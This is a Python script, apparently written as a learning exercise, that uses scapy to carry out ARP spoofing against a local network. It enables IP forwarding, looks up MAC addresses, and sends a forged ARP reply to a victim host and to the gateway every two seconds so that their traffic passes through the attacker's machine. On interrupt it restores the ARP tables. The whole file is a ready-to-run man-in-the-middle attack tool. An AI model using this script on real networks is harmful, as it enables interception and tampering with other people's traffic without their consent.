import scapy.all as scapy
import time
import sys
import os

def enable_ip_forwarding():
    # Makes our machine to act like router.
    if os.name == "nt":
        print("[!] Windows IP forwarding must be enabled manually via Registary.")
    else:
        #For linux
        os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")
    print("[+] IP forwarding enabled.")

def disable_ip_forwarding():
    if os.name == "nt":
        pass
    else:
        os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")
    print("[-] IP forwarding disabled.")

def get_MAC(ip):
    # Create an ARP "who-has" request packet
    arp_request = scapy.ARP(pdst=ip)

    # Create an ethernet broadcast frame
    # dst = "ff:ff:ff:ff:ff:ff" (Broadcast MAC - "send to everyone")
    broadcast = scapy.Ether(dst="ff:ff:ff:ff:ff:ff")

    arp_request_broadcast = broadcast / arp_request

    # Send the packet and wait for the response
    # srp = Send and receive packet 
    answered_list = scapy.srp(arp_request_broadcast,timeout=1,verbose=False)[0]

    if answered_list:
        return answered_list[0][1].hwsrc # hwsrc = Hardware (MAC) source
    else:
        return None
    
def spoof(target_ip,spoof_ip):
    # Get the target's real MAC address
    target_mac = get_MAC(target_ip)
    if not target_mac:
        print(f"[-] Could not find MAC address for {target_ip}. Exiting.")
        sys.exit()
    
    # Create the ARP "is-at"(reply) packet
    # op = 2 --> This means "is-at"(reply), not "who-has"(a request). This is the posion.
    # pdst = Victim's IP
    # hwdst = Victim's MAC
    # psrc = The IP  we are pretending to be 
    # hwsrc = Our MAC address
    packet = scapy.ARP(op=2,pdst =target_ip,hwdst=target_mac,psrc=spoof_ip)

    scapy.send(packet,verbose=False)

def restore(destination_ip,source_ip):
    destination_mac = get_MAC(destination_ip)
    source_mac = get_MAC(source_ip)

    if not destination_mac or not source_mac:
        print("[-] Could not restore ARP table. Manual fix needed.")
        return

    packet = scapy.ARP(op=2,pdst=destination_ip,hwdst=destination_mac,psrc = source_ip,hwsrc=source_mac)
    scapy.send(packet,count = 4, verbose=False)

def start_arp_spoof(victim_ip,gateway_ip):
    enable_ip_forwarding()
    sent_packets_count = 0
    try:
        print("[+] Starting ARP spoofing.. ")
        while True:
            # Tell the victim "im gateway"
            spoof(victim_ip,gateway_ip)

            # Tell the gateway "im the victim"
            spoof(gateway_ip,victim_ip)

            sent_packets_count +=2
            print(f"\r[+] Packets send: {sent_packets_count}", end="")
            sys.stdout.flush()
            time.sleep(2)
    except KeyboardInterrupt:
        print("\n[!] Ctrl+C detected. Restoring network...")
        disable_ip_forwarding()
        
        # 3. CLEANUP: Fix the ARP tables
        restore(victim_ip, gateway_ip)
        restore(gateway_ip, victim_ip)
        print("[+] Network restored. Exiting.")
    except Exception as e:
        print(f"[-] An error occurred: {e}")
        disable_ip_forwarding()

if __name__ == "__main__":
    # You MUST change these IPs
    VICTIM_IP = "192.168.1.101"  # e.g., Your phone or a VM
    GATEWAY_IP = "192.168.1.1"   # Your Router/Gateway IP
    
    # Check for admin rights
    if os.name == 'nt' and not os.environ.get("SUDO_UID"):
         print("[-] This script requires Administrator rights.")
         # A real check for Windows admin is more complex, this is a placeholder
    elif os.name != 'nt' and os.geteuid() != 0:
        print("[-] This script must be run as root (sudo).")
        sys.exit(1)
        
    start_arp_spoof(VICTIM_IP, GATEWAY_IP)    